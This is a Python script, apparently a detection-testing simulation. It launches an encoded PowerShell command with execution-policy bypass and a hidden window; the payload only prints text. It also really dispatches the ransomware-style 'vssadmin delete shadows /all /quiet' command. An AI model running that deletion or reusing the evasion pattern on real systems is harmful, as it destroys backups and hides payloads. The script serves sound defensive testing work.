import subprocess
import base64
import time

def simulate_powershell_attack():
    print("[*] Starting PowerShell Attack Simulation...")
    
    # 1. Base64 encoded payload that downloads a simulated malware and attempts to run it
    # This is a benign command: Write-Host 'Simulated Malware Executed'
    benign_script = "Write-Host 'Simulated Malware Executed'; Start-Sleep -s 2"
    encoded_script = base64.b64encode(benign_script.encode('utf-16le')).decode('utf-8')
    
    # 2. Command execution mimicking attack behavior (hidden window, bypass execution policy)
    ps_command = f"powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand {encoded_script}"
    
    print(f"[+] Executing suspicious PowerShell command:\n    {ps_command}")
    try:
        process = subprocess.Popen(ps_command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        stdout, stderr = process.communicate()
        print(f"[+] Command executed successfully. Output: {stdout.decode('utf-8').strip()}")
    except Exception as e:
        print(f"[!] Failed to execute PowerShell simulation: {e}")

    # 3. Simulate shadow copy deletion attempt
    print("[*] Attempting simulated shadow copy deletion (vssadmin)...")
    vss_command = "vssadmin.exe delete shadows /all /quiet"
    print(f"[+] Executing: {vss_command}")
    try:
        # We don't actually want to run this with admin privileges during simulation, 
        # so we'll just run it normally which should trigger telemetry but fail to execute
        process = subprocess.Popen(vss_command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        time.sleep(1)
        print("[+] Simulated vssadmin command dispatched.")
    except Exception as e:
        print(f"[!] Failed to execute vssadmin simulation: {e}")

    print("[+] PowerShell attack simulation completed.")

if __name__ == "__main__":
    simulate_powershell_attack()
